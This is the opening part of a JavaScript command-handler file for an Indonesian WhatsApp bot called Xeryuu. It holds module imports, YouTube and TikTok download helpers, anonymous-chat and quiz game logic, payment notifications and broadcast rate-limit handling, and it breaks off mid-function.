
//🔰 Creator : Xnalz
//🔰 Telegram : https://t.me/XnalzNotDev
//🔰 Nomor Whatsapp : 6283116282076
//🔰 ©xnalznotdev
// JANGAN MENGUBAH CREDIT DARI SCRIPT INI, JIKA KETAHUAN MAKA AKAN DIKENAKAN SANKSI DAN KONSEKUENSI ©xnalz
process.on('uncaughtException', console.error)
process.on('unhandledRejection', console.error)

import {
  consumeCommandQuota, isLegacyLimitedCommand, sendQuotaReport, hasCommandInput, isInputPromptReply, judgeRun, trackConnSends
} from '../library/toolsLimit.js';
// Catatan balasan per pesan; dipakai supaya command tanpa input (hanya petunjuk pemakaian) tidak memotong limit.
const xeryuuReplyLog = new WeakMap();
import { rincianError } from '../library/rincianError.js';
import { isMediaUnavailableError, mediaUnavailableNotice } from '../library/mediaFallback.js';
import { XERYUU_COMMAND_NAMES } from '../library/commandManifest.js';
const { createCommandQueue } = globalThis.sharedServices;
import { styleXeryuuReplyText } from '../library/replyStyle.js';
const runUnknownCommandFallback = environment => globalThis.sharedServices.runLegacyUnknownCommand(environment);
import * as settingsModule from "../settings.js";
import * as fsModule from "fs";
import * as pathModule from "path";
import * as persistentGroupSettingsModule from "../library/persistentGroupSettings.js";
const scheduledBroadcastModule = { default: globalThis.sharedServices.scheduledBroadcast };
import * as utilModule from "util";
import * as jimpModule from "jimp";
import * as axiosModule from "axios";
import * as authenModule from "../authen.js";
import * as chalkModule from "chalk";
import * as ytSearchModule from "yt-search";
import * as youtubeScraperModule from "@vreden/youtube_scraper";
import * as musicDownloaderModule2 from "../library/musicDownloader.js";
import { sendYoutubeAudio } from "../library/ytmp4Mornye.js";
import * as scraprDownloaderModule from "../library/scraprDownloader.js";
import * as ruhendScraperModule from "ruhend-scraper";
import * as jsConfuserModule from "js-confuser";
import * as performanceNowModule from "performance-now";
import * as momentTimezoneModule from "moment-timezone";
import * as nodeOsUtilsModule from "node-os-utils";
import * as cheerioModule from "cheerio";
import * as osModule from "os";
import * as cfontsModule from "cfonts";
import * as pinoModule from "pino";
import * as ssh2Module from "ssh2";
import * as nodeFetchModule from "node-fetch";
import * as cryptoModule from "crypto";
import * as afkModule from "../library/afk.js";
import * as ampremModule from "../library/amprem.js";
import * as uploadenModule from "../library/uploaden.js";
import * as githubUpdateUserModule from "../library/githubUpdateUser.js";
import * as vmModule from "vm";
import * as childProcessModule from "child_process";
import * as baileysModule from '@whiskeysockets/baileys';
import { resolveBaileys } from '../library/baileysLoader.js';
import * as antipromosiModule from "../library/antipromosi.js";
import * as antivirtexModule from "../library/antivirtex.js";
import * as antibotModule from "../library/antibot.js";
import * as lumaModule from "../library/luma.js";
import * as rwmModule from "../library/rwm.js";
import * as userBanModule from "../library/userBan.js";
import * as scrapePrimbonModule from "scrape-primbon";
import * as scraperModule from "../library/scraper.js";
import * as pinterestCarouselModule from "../library/pinterestCarousel.js";
import * as paymentCarouselModule from "../library/paymentCarousel.js";
import * as transactionQrDeliveryModule from "../library/transactionQrDelivery.js";
import * as transactionQrInteractiveModule from "../library/transactionQrInteractive.js";
import * as rpgFunIntegrationModule from "../library/rpgFunIntegration.js";
import * as converterModule from "../library/converter.js";
import * as uploaderModule from "../library/uploader.js";
import * as functionModule from "../library/function.js";
import * as dhnApiModule from "dhn-api";
import * as upchModule from "../library/upch.js";
import * as xeryuuFeaturesModule from "../library/XeryuuV18.js";
import * as gamesModule from "../library/games.js";
import * as xeryuuExtensionModule from "../library/xeryuuExtension.js";
import * as tourlModule from "../library/tourl.js";
import * as bratModule from "../library/brat.js";
import * as indonesiaToolsModule from "../library/indonesiaTools.js";
import * as xeryuuExtrasModule from "../library/xeryuuExtras.js";
import * as caklontongModule from "../library/caklontong.js";
import * as richhtmlModule from "../library/richhtml.js";
import * as richmediaModule from "../library/richmedia.js";
import * as richspotifyModule from "../library/richspotify.js";
import * as storyeditModule from "../library/storyedit.js";
import * as funmenuModule from "../library/funmenu.js";
import * as hdModule from "../library/hd.js";
import * as richstalkModule from "../library/richstalk.js";
import * as judiModule from "../library/judi.js";
import * as economyModule from "../library/economy.js";
import * as telegramModule from "../telegram.js";
import * as topupModule from "../library/topup.js";
import * as nokosModule from "../library/nokos.js";
import * as depositModule from "../library/deposit.js";
import * as convertPulsaModule from "../library/convertPulsa.js";
import * as purchasePaymentModule from "../library/purchasePayment.js";
import * as storeModule from "../library/store.js";
import * as jadibotModule from "../library/jadibot.js";
import * as sewaModule from "../library/sewa.js";
import * as antikudetaModule from "../library/antikudeta.js";
import * as listModule from "../library/list.js";
import * as fileTypeModule from "file-type";
import * as canvasModule from "@napi-rs/canvas";
import * as fsPromisesModule from "fs/promises";
import * as formDataModule from "form-data";
import * as werewolfModule from "../library/werewolf.js";
import * as sharpModule from "sharp";
import * as mimeTypesModule from "mime-types";
import * as antideleteModule from "../library/antidelete.js";
import { dispatchXeryuuPassiveHooks } from '../library/legacyPluginCompat.js';
import * as unzipperModule from "unzipper";
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';
import cekQr from "../library/cekQr.js";
import { bolehProsesMedia, chatSendiri } from "../library/pesanMediaMasuk.js";
import audioSticker from "../library/audioSticker.js";
const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(dirname(__filename));
const require = createRequire(import.meta.url);
settingsModule.default;
const fs = (fsModule.default ?? fsModule);
const path = (pathModule.default ?? pathModule);
const projectPath = (...parts) => path.join(__dirname, ...parts);
const persistentGroupSettings = persistentGroupSettingsModule.default;
const scheduledBroadcastService = scheduledBroadcastModule.default;
const reportedProjectReadErrors = new Set();
const projectAssetCache = new Map();
function readProjectJson(filePath, fallback) {
  const file = path.isAbsolute(String(filePath))
    ? String(filePath)
    : projectPath(String(filePath).replace(/^\.?[\/]+/, ''));
  try {
    const parsed = JSON.parse(fs.readFileSync(file, 'utf8'));
    return parsed === undefined || parsed === null ? fallback : parsed;
  } catch (error) {
    const key = `${file}:${error?.code || error?.name || 'read-error'}`;
    if (!reportedProjectReadErrors.has(key)) {
      reportedProjectReadErrors.add(key);
      if (error?.code !== 'ENOENT') console.error(`[PROJECT JSON READ] ${file}: ${error?.message || error}`);
    }
    return fallback;
  }
}
function readProjectAsset(filePath) {
  const file = path.isAbsolute(String(filePath)) ? String(filePath) : projectPath(String(filePath).replace(/^\.?[\/]+/, ''));
  if (projectAssetCache.has(file)) return projectAssetCache.get(file);
  try {
    const buffer = fs.readFileSync(file);
    projectAssetCache.set(file, buffer);
    return buffer;
  } catch (error) {
    const key = `${file}:${error?.code || error?.name || 'read-error'}`;
    if (!reportedProjectReadErrors.has(key)) {
      reportedProjectReadErrors.add(key);
      console.error(`[PROJECT ASSET READ] ${file}: ${error?.message || error}`);
    }
    return Buffer.alloc(0);
  }
}
const DB_FILE = projectPath('library', 'database', 'database.json');
const util = (utilModule.default ?? utilModule);
const jimp = (jimpModule.default ?? jimpModule);
const axios = (axiosModule.default ?? axiosModule);

let xeryuuLocalAuth = {};
try {
  xeryuuLocalAuth = authenModule.default || {};
} catch {}
const xeryuuPrivateApiKeys = xeryuuLocalAuth.apiKeys && typeof xeryuuLocalAuth.apiKeys === 'object'
  ? xeryuuLocalAuth.apiKeys
  : {};
function getXeryuuPrivateKey(name, envName, globalNames = []) {
  const candidates = [
    process.env[envName],
    ...globalNames.map(key => global[key]),
    global.xeryuuApiKeys?.[name],
    xeryuuPrivateApiKeys[name]
  ];
  const found = candidates.find(value => typeof value === 'string' && value.trim());
  return found ? String(found).trim() : '';
}
const chalk = (chalkModule.default ?? chalkModule);
const xeryuuYoutubeSearchEngine = (ytSearchModule.default ?? ytSearchModule);
function parseXeryuuYoutubeSearchHtml(html) {
  const marker = 'var ytInitialData = ';
  const start = String(html || '').indexOf(marker);
  if (start === -1) return [];
  const jsonStart = start + marker.length;
  const end = html.indexOf(';</script>', jsonStart);
  if (end === -1) return [];
  let data;
  try { data = JSON.parse(html.slice(jsonStart, end)); } catch { return []; }
  const videos = [];
  const walk = node => {
    if (!node || typeof node !== 'object' || videos.length >= 20) return;
    if (node.videoRenderer) {
      const v = node.videoRenderer;
      const videoId = v.videoId;
      const title = v.title?.runs?.[0]?.text || v.title?.simpleText || '';
      if (videoId && title) {
        videos.push({
          title,
          videoId,
          url: `https://www.youtube.com/watch?v=${videoId}`,
          timestamp: v.lengthText?.simpleText || '',
          seconds: 0,
          views: 0,
          author: { name: v.ownerText?.runs?.[0]?.text || v.longBylineText?.runs?.[0]?.text || '-' },
          thumbnail: v.thumbnail?.thumbnails?.slice(-1)?.[0]?.url || `https://i.ytimg.com/vi/${videoId}/hqdefault.jpg`
        });
      }
    }
    for (const key in node) {
      const value = node[key];
      if (Array.isArray(value)) value.forEach(walk);
      else if (value && typeof value === 'object') walk(value);
    }
  };
  walk(data);
  return videos;
}
// Pencarian cadangan langsung ke YouTube lewat axios. Dipakai hanya kalau yt-search gagal
// (termasuk error "Header overflow" yang muncul saat YouTube membalas dengan banyak sekali
// Set-Cookie consent). Cookie consent dikirim lebih dulu supaya YouTube tidak perlu membalas
// dengan header sebanyak itu.
async function xeryuuYoutubeSearchFallback(query) {
  const q = String(query || '').trim();
  if (!q) return [];
  const { data: html } = await axios.get('https://www.youtube.com/results', {
    params: { search_query: q, hl: 'en', gl: 'US' },
    headers: {
      'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
      'accept-language': 'en-US,en;q=0.9',
      cookie: 'CONSENT=YES+1; SOCS=CAI'
    },
    timeout: 20000,
    maxRedirects: 5
  });
  return parseXeryuuYoutubeSearchHtml(String(html || ''));
}
async function yts(input) {
  try {
    const result = await xeryuuYoutubeSearchEngine(input);
    const hasResult = (Array.isArray(result?.videos) && result.videos.length) || (Array.isArray(result?.all) && result.all.length);
    if (hasResult) return result;
  } catch {}
  const query = typeof input === 'string' ? input : String(input?.query || input?.search || '');
  const videos = await xeryuuYoutubeSearchFallback(query).catch(() => []);
  return { videos, all: videos };
}
const ytdl = (youtubeScraperModule.default ?? youtubeScraperModule);
const {
  downloadYouTubeAudio, downloadYouTubeVideo, normalizeYouTubeUrl, searchYouTubeMusic,
  searchSpotifyTracks, validSpotifyTrackUrl, downloadSpotifyAudio
} = musicDownloaderModule2.default;
const {
  resolveScraprPlatform, extractScrapr, sendScraprToWhatsApp, normalizeInstagramPostUrl
} = scraprDownloaderModule.default;
const { ytmp3, ytmp4 } = (ruhendScraperModule.default ?? ruhendScraperModule)
const JsConfuser = (jsConfuserModule.default ?? jsConfuserModule);
const speed = (performanceNowModule.default ?? performanceNowModule);
const moment = (momentTimezoneModule.default ?? momentTimezoneModule);
const nou = (nodeOsUtilsModule.default ?? nodeOsUtilsModule);
const cheerio = (cheerioModule.default ?? cheerioModule);
const os = (osModule.default ?? osModule);
const { say } = (cfontsModule.default ?? cfontsModule)
const pino = (pinoModule.default ?? pinoModule);
const { Client } = (ssh2Module.default ?? ssh2Module);
const fetch = (nodeFetchModule.default ?? nodeFetchModule);
const crypto = (cryptoModule.default ?? cryptoModule);

const TIKTOK_DOWNLOAD_SELECTIONS = new Map();
const TIKTOK_DOWNLOAD_SELECTION_TTL = 5 * 60 * 1000;
const TIKTOK_DOWNLOAD_SELECTION_MAX = 250;
function pruneTikTokDownloadSelections(now = Date.now()) {
  for (const [token, selection] of TIKTOK_DOWNLOAD_SELECTIONS) {
    if (!selection || Number(selection.expiresAt || 0) <= now) {
      TIKTOK_DOWNLOAD_SELECTIONS.delete(token);
    }
  }
}
function createTikTokDownloadSelection({ sender, chat, url, result }) {
  const now = Date.now();
  pruneTikTokDownloadSelections(now);
  while (TIKTOK_DOWNLOAD_SELECTIONS.size >= TIKTOK_DOWNLOAD_SELECTION_MAX) {
    const oldestToken = TIKTOK_DOWNLOAD_SELECTIONS.keys().next().value;
    if (!oldestToken) break;
    TIKTOK_DOWNLOAD_SELECTIONS.delete(oldestToken);
  }
  let token;
  do { token = crypto.randomBytes(6).toString('hex'); }
  while (TIKTOK_DOWNLOAD_SELECTIONS.has(token));
  TIKTOK_DOWNLOAD_SELECTIONS.set(token, {
    sender: String(sender || ''),
    chat: String(chat || ''),
    url: String(url || ''),
    result,
    createdAt: now,
    expiresAt: now + TIKTOK_DOWNLOAD_SELECTION_TTL,
    processing: false
  });
  return token;
}
function getTikTokDownloadSelection(token, sender, chat) {
  const key = String(token || '').trim();
  pruneTikTokDownloadSelections();
  const selection = TIKTOK_DOWNLOAD_SELECTIONS.get(key);
  if (!selection)
    return { error: 'Pilihan download TikTok sudah kedaluwarsa. Kirim ulang perintah TikTok dengan link yang sama.' };
  if (selection.sender !== String(sender || '') || selection.chat !== String(chat || '')) {
    return {
      error: 'Tombol ini dibuat oleh pengguna/chat lain. Kirim link TikTok sendiri untuk membuat pilihan baru.',
      unauthorized: true
    };
  }
  return { selection, token: key };
}
let afk = afkModule.default;
let afkList = readProjectJson('library/database/user.json', [])
if (!Array.isArray(afkList)) afkList = []
const ampremium = ampremModule.default;
const { uploaden } = uploadenModule.default
const githubUpdateUser = githubUpdateUserModule.default
const vm = (vmModule.default ?? vmModule);
const { exec, spawn, execSync } = (childProcessModule.default ?? childProcessModule);
const totalfitur = async () => {

  const loader = await xeryuuPluginLoaderPromise;
  await loader.loadPlugins();
  const commands = new Set();
  for (const plugin of loader.getPlugins()) {
    for (const name of (Array.isArray(plugin.commands) ? plugin.commands : [])) {
      const command = String(name || '').trim().toLowerCase();

      if (command && !command.startsWith('legacy-')) commands.add(command);
    }
  }
  return commands.size;
};
globalThis.__xeryuuTotalFeatures = totalfitur;
const {
  default: WAConnection, BufferJSON, WA_DEFAULT_EPHEMERAL, generateWAMessageFromContent, proto,
  getBinaryNodeChildren, useMultiFileAuthState, generateWAMessageContent,
  downloadContentFromMessage, generateWAMessage, prepareWAMessageMedia, areJidsSameUser,
  getContentType
} = resolveBaileys(baileysModule)

const {
  handleAntiPromosi,
  clearGroupChallenges
} = antipromosiModule.default
const { analyzeVirtex } = antivirtexModule.default
const antiBotService = antibotModule.default
const Luma = lumaModule.default
const ezremove = rwmModule.default
const userBanService = (userBanModule.default ?? userBanModule)
const bannedFile = userBanService.BANNED_FILE
const { Primbon } = (scrapePrimbonModule.default ?? scrapePrimbonModule)
const primbon = new Primbon()

const contactsData = readProjectJson('library/database/contacts.json', [])
const ownersData = readProjectJson('library/database/owner.json', [])
const premiumData = readProjectJson('library/database/premium.json', [])
const listData = readProjectJson('library/database/list.json', [])
const contacts = Array.isArray(contactsData) ? contactsData : []
const owners = Array.isArray(ownersData) ? ownersData : []
const premium = Array.isArray(premiumData) ? premiumData : []
const list = Array.isArray(listData) ? listData : []
const { pinterest, pinterest2, pinterestSearch, remini, mediafire, tiktokDl, ephoto} = scraperModule.default;
const { createPinterestCarouselSender, sendPinterestSearchFallback } = pinterestCarouselModule.default;
const { createPaymentCarouselSender } = paymentCarouselModule.default;
const { sendQrImageMessage } = transactionQrDeliveryModule.default;
const { sendQrWithButtonsInteractive } = transactionQrInteractiveModule.default;
const xeryuuRpgFunIntegration = rpgFunIntegrationModule.default;
const sendXeryuuPaymentCarousel = createPaymentCarouselSender({
  proto,
  generateWAMessageFromContent,
  prepareWAMessageMedia,
  projectRoot: __dirname
});
const { toAudio, toPTT, toVideo, ffmpeg } = converterModule.default
const { CatBox, TelegraPh, floNime, uptotelegra } = uploaderModule.default
const { getDevice } = resolveBaileys(baileysModule)
const {
  unixTimestampSeconds, generateMessageTag, processTime, webApi, getRandom, getBuffer, fetchJson,
  runtime, clockString, sleep, isUrl, getTime, formatDate, tanggal, formatp, jsonformat, reSize,
  toHD, logic, generateProfilePicture, bytesToSize, checkBandwidth, getSizeMedia, parseMention,
  getGroupAdmins, readFileTxt, readFileJson, getHashedPassword, generateAuthToken, cekMenfes,
  generateToken, batasiTeks, randomText, isEmoji, getTypeUrlMedia, pickRandom, toIDR, capital
} = functionModule.default;
const {
  FajarNews, BBCNews, metroNews, CNNNews, iNews, KumparanNews, TribunNews, DailyNews, DetikNews,
  OkezoneNews, CNBCNews, KompasNews, SindoNews, TempoNews, IndozoneNews, AntaraNews, RepublikaNews,
  VivaNews, KontanNews, MerdekaNews, KomikuSearch, AniPlanetSearch, KomikFoxSearch,
  KomikStationSearch, MangakuSearch, KiryuuSearch, KissMangaSearch, KlikMangaSearch, PalingMurah,
  LayarKaca21, AminoApps, Mangatoon, WAModsSearch, Emojis, CoronaInfo, JalanTikusMeme, Cerpen,
  Quotes, Couples, Darkjokes
} = (dhnApiModule.default ?? dhnApiModule);
const { targetChannelData, loadTargetChannel, saveTargetChannel } = upchModule.default;
const { UploadFileUgu } = uploaderModule.default
const xeryuuV18Features = xeryuuFeaturesModule.default
const gameHub = gamesModule.default
const xeryuuExtension = xeryuuExtensionModule.default
const tourlService = tourlModule.default
const bratService = bratModule.default
const indonesiaTools = indonesiaToolsModule.default
const xeryuuExtras = xeryuuExtrasModule.default
const caklontongService = caklontongModule.default
const { sendRichHtmlGame, listRichHtmlGames } = richhtmlModule.default
const { sendRichYoutube, sendRichTourl, searchYouTube, resolveYouTubeAudio, publicApiBase } = richmediaModule.default
const { sendRichSpotify } = richspotifyModule.default
const storyEditService = storyeditModule.default
const funMenu = funmenuModule.default

const xeryuuPluginLoaderPromise = import('../library/pluginLoader.js').then(({ createPluginLoader }) =>
  createPluginLoader({ pluginDir: path.join(__dirname, 'plugins') })
)

void xeryuuPluginLoaderPromise
  .then(loader => loader.loadPlugins())
  .catch(error => console.error('[XERYUU PLUGIN] Inisialisasi ESM loader gagal:', error?.stack || error))

const FUN_MENU_REPLY_COMMANDS = new Set([
  ...xeryuuRpgFunIntegration.getCommandNames(),
  'funmenu', 'apakah', 'bisakah', 'kapankah', 'bagaimanakah',
  'can', 'is', 'when', 'where', 'what', 'how', 'quiz',
  'katasenja', 'katailham', 'quotes', 'puisi', 'motivasi',
  'cekganteng', 'cekcantik', 'cekgay', 'ceklesbi', 'ceksifat', 'sifat',
  'cekhobi', 'cekhoby', 'cekhobby', 'cekjodoh', 'jodoh', 'cekpasangan',
  'kerangajaib', 'coinflip', 'lemparkoin', '8ball', 'magic8ball', 'pujian',
  'roast', 'truth', 'dare', 'wouldyourather', 'pilihsatu', 'pilih',
  'ramalkeberuntungan', 'pantun', 'faktaunik', 'jadian', 'terima', 'tolak',
  'putus', 'wangy', 'rate', 'top', 'cekkhodam', 'cekgila', 'cekwaras',
  'bego', 'goblok', 'janda', 'perawan', 'babi', 'tolol', 'pekok', 'jancok',
  'pinter', 'pintar', 'asu', 'bodoh', 'gay', 'lesby', 'bajingan', 'anjing',
  'anjg', 'anjj', 'anj', 'ngentod', 'ngentot', 'monyet', 'mastah', 'newbie',
  'bangsat', 'bangke', 'sange', 'sangean', 'dakjal', 'horny', 'wibu', 'puki',
  'puqi', 'peak', 'pantex', 'pantek', 'setan', 'iblis', 'cacat', 'yatim', 'piatu'
])
const hdService = hdModule.default
const { sendRichStalk, formatStalkError } = richstalkModule.default
const judi = judiModule.default
const economy = economyModule.default
const telegramService = telegramModule.default
const topupService = topupModule.default
const nokosService = nokosModule.default
const depositService = depositModule.default
const convertPulsaService = convertPulsaModule.default
const purchasePayment = purchasePaymentModule.default
const storeService = storeModule.default
const jadibotService = jadibotModule.default
const sewaService = sewaModule.default
const antiKudetaService = antikudetaModule.default
let convertPulsaActiveConn = null
const convertPulsaStatusLabel = status => ({
  CREATING: 'Membuat pesanan', WAITING_TRANSFER: 'Menunggu transfer pulsa', PROCESSING: 'Pulsa diterima / pencairan diproses',
  SUCCESS: 'Selesai', FAILED: 'Gagal', EXPIRED: 'Kedaluwarsa', CREATE_FAILED: 'Ditolak provider', REVIEW_REQUIRED: 'Perlu rekonsiliasi'
}[String(status || '').toUpperCase()] || String(status || 'Tidak diketahui'))
convertPulsaService.setNotifier(async (transaction, previousStatus) => {
  const message = `🔄 UPDATE CONVERT PULSA\n\nReferensi: ${transaction.ref}\nOperator: ${transaction.operatorName || '-'}\nNominal pulsa: Rp${convertPulsaService.formatMoney(transaction.amount)}\nStatus sebelumnya: ${convertPulsaStatusLabel(previousStatus)}\nStatus terbaru: ${convertPulsaStatusLabel(transaction.status)}\n\nCek detail melalui ${transaction.channel === 'telegram' ? '/cpstatus ' : '.' + 'cpstatus '}${transaction.ref}.`
  if (transaction.channel === 'telegram') {
    await telegramService.sendTelegramMessage(transaction.userId, message)
    return
  }
  if (convertPulsaActiveConn && transaction.userId) {
    await convertPulsaActiveConn.sendMessage(transaction.userId, { text: message })
  }
})
convertPulsaService.startPoller()
const monospace = (text) => `\`\`\`${text}\`\`\``;

async function getXeryuuContactNameSafe(conn, jid, fallback = '') {
  const rawJid = String(jid || '').trim()
  const jidName = rawJid.includes('@') ? rawJid.split('@')[0].split(':')[0] : rawJid
  const fallbackName = String(fallback || '').trim() || jidName || 'Pengguna'
    if (!rawJid) return fallbackName

  try {
    if (typeof conn?.getName === 'function') {
      const result = await conn.getName(rawJid)
      const displayName = String(result ?? '').replace(/[\r\n\t]/g, ' ').replace(/\s+/g, ' ').trim()
      if (displayName) return displayName
    }
  } catch (error) {

  }
  return fallbackName
}

const anonymousQueue = []
const anonymousSessions = new Map()
const groupGameState = new Map()

const QUIZ_LIST = [
  { q: 'Planet terbesar di tata surya adalah?', a: ['Jupiter','Saturnus','Bumi','Neptunus'], answer: 'jupiter' },
  { q: 'Ibukota Indonesia adalah?', a: ['Jakarta','Bandung','Surabaya','Medan'], answer: 'jakarta' },
  { q: 'Hasil dari 12 x 8 adalah?', a: ['96','86','108','88'], answer: '96' },
  {
    q: 'Hewan yang dikenal sebagai mamalia terbesar adalah?',
    a: ['Paus biru','Gajah Afrika','Jerapah','Badak putih'],
    answer: 'paus biru'
  },
  { q: 'Simbol kimia untuk emas adalah?', a: ['Au','Ag','Fe','Cu'], answer: 'au' },
  { q: 'Benua terluas di dunia adalah?', a: ['Asia','Afrika','Eropa','Amerika Selatan'], answer: 'asia' },
  { q: 'Berapa sisi yang dimiliki segi enam?', a: ['6','5','7','8'], answer: '6' },
  {
    q: 'Bahasa resmi yang digunakan di Brasil adalah?',
    a: ['Portugis','Spanyol','Inggris','Prancis'],
    answer: 'portugis'
  }
]

const TRIVIA_LIST = [
  { q: 'Gunung tertinggi di dunia diukur dari permukaan laut adalah?', answer: 'everest', display: 'Mount Everest' },
  { q: 'Berapa jumlah hari dalam satu minggu?', answer: '7', display: '7' },
  { q: 'Samudra terbesar di dunia adalah?', answer: 'pasifik', display: 'Samudra Pasifik' },
  { q: 'Organ tubuh manusia yang memompa darah adalah?', answer: 'jantung', display: 'Jantung' },
  { q: 'Berapa jumlah planet dalam tata surya menurut klasifikasi modern?', answer: '8', display: '8' },
  { q: 'Hewan darat tercepat adalah?', answer: 'cheetah', display: 'Cheetah' },
  { q: 'Satuan dasar SI untuk panjang adalah?', answer: 'meter', display: 'Meter' },
  { q: 'Proses tumbuhan membuat makanan dengan bantuan cahaya disebut?', answer: 'fotosintesis', display: 'Fotosintesis' }
]

const SONG_LIST = [
  {
    artist: 'Mahalini',
    hint: 'Penyanyi Indonesia; lagu ini dikenal dengan tema hubungan dan perasaan.' ,
    answer: 'sial'
  },
  {
    artist: 'Tulus',
    hint: 'Penyanyi Indonesia; salah satu lagunya membahas perjalanan dan rasa syukur.' ,
    answer: 'manusia kuat'
  },
  {
    artist: 'Hindia',
    hint: 'Penyanyi Indonesia; dikenal dengan lagu-lagu bertema kehidupan dan keresahan.' ,
    answer: 'evaluasi'
  },
  {
    artist: 'NOAH',
    hint: 'Band Indonesia; salah satu lagu terkenalnya memakai kata yang berarti menunggu.' ,
    answer: 'menunggu kamu'
  },
  {
    artist: 'Sheila On 7',
    hint: 'Band Indonesia; lagu ini terkenal dengan tema perpisahan dan kenangan.' ,
    answer: 'sephia'
  },
  {
    artist: 'Dewa 19',
    hint: 'Band Indonesia; salah satu lagu populernya berbicara tentang cinta dan kesetiaan.' ,
    answer: 'kangen'
  }
]

function normalizeGameAnswer(value) {
  return String(value || '').toLowerCase().trim().replace(/[^a-z0-9\s]/g, '').replace(/\s+/g, ' ')
}

function randomItem(arr) {
  return arr[Math.floor(Math.random() * arr.length)]
}

function gameKey(chat) {
  return String(chat || '')
}

function removeFromAnonymousQueue(jid) {
  const index = anonymousQueue.indexOf(jid)
  if (index !== -1) anonymousQueue.splice(index, 1)
}

function randomNomor(min, max = null) {
  if (max !== null) {
    min = Math.ceil(min);
    max = Math.floor(max);
    return Math.floor(Math.random() * (max - min + 1)) + min;
  } else {
    return Math.floor(Math.random() * min) + 1;
  }
}

const gamewaktu = 60;
let xnalzMemory = {}
let onlygc = false
let xnalzAuto = false
let autoRes = true
const DEFAULT_USER_LIMIT = 30

async function startAnonymous(conn, jid) {
  if (anonymousSessions.has(jid)) {
    return conn.sendMessage(jid, {
      text: `\`\`\`❌ Kamu masih terhubung dengan pasangan anonymous.\n\nGunakan .anon stop terlebih dahulu.\`\`\``
    })
  }

  if (anonymousQueue.includes(jid)) {
    return conn.sendMessage(jid, {
      text: `\`\`\`⏳ Kamu masih menunggu pasangan anonymous.\`\`\``
    })
  }

  if (anonymousQueue.length > 0) {
    const partner = anonymousQueue.shift()

    anonymousSessions.set(jid, partner)
    anonymousSessions.set(partner, jid)

    await conn.sendMessage(jid, {
      text: `\`\`\`🟢 Anonymous Chat Terhubung!*\n\nSilakan mulai mengobrol.\n\nKetik .anon stop untuk keluar.\`\`\``
    })

    await conn.sendMessage(partner, {
      text: '🟢 Anonymous Chat Terhubung!\n\nSilakan mulai mengobrol.\n\nKetik .anon stop untuk keluar.'
    })
    return
  }
  anonymousQueue.push(jid)
  return conn.sendMessage(jid, {
    text: `\`\`\`🔎 Mencari pasangan anonymous...\n\nKamu masuk antrean. Tunggu pengguna lain.\`\`\``
  })
}

async function stopAnonymous(conn, jid) {
  if (anonymousQueue.includes(jid)) {
    removeFromAnonymousQueue(jid)

    return conn.sendMessage(jid, {
      text: `\`\`\`🔴 Kamu keluar dari antrean anonymous.\`\`\``
    })
  }

  const partner = anonymousSessions.get(jid)

  if (!partner) {
    return conn.sendMessage(jid, {
      text: `\`\`\`❌ Kamu tidak sedang berada di anonymous chat.\`\`\``
    })
  }
  anonymousSessions.delete(jid)
  anonymousSessions.delete(partner)
  await conn.sendMessage(jid, {
    text: `\`\`\`🔴 Anonymous Chat dihentikan.\`\`\``
  })
  await conn.sendMessage(partner, {
    text: `\`\`\`🔴 Pasangan anonymous keluar dari chat\`\`\``
  })
}

let xeryuuCommandQueueRunning = false
let xeryuuQueueLastCleanupAt = 0
const XERYUU_MAX_PENDING_COMMANDS = 80
const XERYUU_QUEUE_NOTICE_INTERVAL_MS = 3000

const XERYUU_BROADCAST_QUEUE_BYPASS_COMMANDS = new Set([
  'broadcast', 'bc', 'stopbroadcast', 'broadcaststop', 'stopbc', 'broadcaststatus', 'bcstatus'
])
const xeryuuCommandQueueCore = createCommandQueue({
  maxPending: XERYUU_MAX_PENDING_COMMANDS,
  noticeIntervalMs: XERYUU_QUEUE_NOTICE_INTERVAL_MS,
  bypassCommands: XERYUU_BROADCAST_QUEUE_BYPASS_COMMANDS,
  onStateChange: state => { xeryuuCommandQueueRunning = state.running }
})
const xeryuuCommandQueue = xeryuuCommandQueueCore.waiting
const xeryuuQueueNoticeAt = xeryuuCommandQueueCore.noticeAt
if (!global.broadcastState || typeof global.broadcastState !== 'object') {
  global.broadcastState = {
    active: false,
    stopRequested: false,
    status: 'idle',
    startedAt: 0,
    finishedAt: 0,
    targetCount: 0,
    processed: 0,
    sent: 0,
    failed: 0,
    skippedBlacklist: 0,
    limit: null,
    currentJid: '',
    startChat: '',
    lastError: ''
  }
}

function isXeryuuBroadcastSocketReady(socket) {
  if (!socket || typeof socket.sendMessage !== 'function') return false
  if (socket.isConnected === false) return false
  const readyState = socket.ws?.readyState
  if (typeof readyState === 'number' && readyState !== 1) return false
  return socket.isConnected === true || readyState === 1 || typeof socket.isConnected === 'undefined'
}

function isXeryuuBroadcastConnectionError(error) {
  const message = String(error?.message || error || '')
  return /connection\s*closed|connection\s+is\s+closed|websocket[^\n]*closed|socket[^\n]*closed|not connected|connection lost|timed?\s*out|koneksi[^\n]*tidak pulih|econnreset|econnclosed/i.test(message)
}

function isXeryuuBroadcastRateLimitError(error) {
  const message = String(error?.message || error?.data?.message || error || '')
  const status = Number(error?.status || error?.statusCode || error?.output?.statusCode || error?.data)
  return status === 429 ||
    error?.data === 429 ||
    /rate[-_ ]?overlimit|rate[-_ ]?limit|over[-_ ]?limit|too many requests|retry[- ]?after|\b429\b|slow down/i.test(message)
}

const XERYUU_BROADCAST_RATE_LIMIT_BACKOFF_MS = [30000, 60000, 120000, 240000]
function xeryuuBroadcastRateLimitBackoffMs(retryIndex) {
  const index = Math.max(0, Math.min(XERYUU_BROADCAST_RATE_LIMIT_BACKOFF_MS.length - 1, Number(retryIndex) || 0))
  return XERYUU_BROADCAST_RATE_LIMIT_BACKOFF_MS[index]
}

async function waitXeryuuBroadcastDelay(ms, state) {
  let elapsed = 0
  while (elapsed < ms && !state?.stopRequested) {
    const chunk = Math.min(250, ms - elapsed)
    await new Promise(resolve => setTimeout(resolve, chunk))
    elapsed += chunk
  }
  return !state?.stopRequested
}

async function waitForXeryuuBroadcastSocket(fallbackSocket, state, options = {}) {
  const timeoutMs = Math.max(10000, Number(options.timeoutMs) || 10 * 60 * 1000)
  const excludeSocket = options.excludeSocket || null
  const startedAt = Date.now()
  let loggedWaiting = false

  while (Date.now() - startedAt < timeoutMs) {
    if (state?.stopRequested) return { socket: null, stopped: true, timedOut: false }
    const currentSocket = global.mainSocket || fallbackSocket || null
